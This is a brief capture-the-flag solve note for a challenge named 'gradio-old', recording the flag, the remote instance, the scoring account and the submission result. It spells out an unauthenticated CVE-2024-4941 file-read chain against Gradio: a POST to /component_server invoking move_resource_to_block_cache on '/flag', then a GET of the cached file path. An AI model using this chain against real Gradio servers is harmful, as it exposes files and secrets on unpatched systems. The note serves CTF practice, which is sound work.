# gradio-old — SOLVED (flag{gradio_old_3a36023693})

CVE-2024-4941 chain, no auth: `POST /component_server {component_id:3,
fn_name:"move_resource_to_block_cache", data:"/flag"}` returns `/tmp/gradio/<sha>/flag`, then
`GET /file=<that>` returns the flag bytes. Negative control `GET /file=/flag` -> 403.
Verified locally against `ctf-gradio-old` (fake flag) and on remote instance
`gradio-old-de685e423013.challs.yccyber.club:80`. Account `homodeus` holds the solve (605 pts);
submit returned 409 already-solved. Details: `challenges/gradio-old/RESULT.md`.
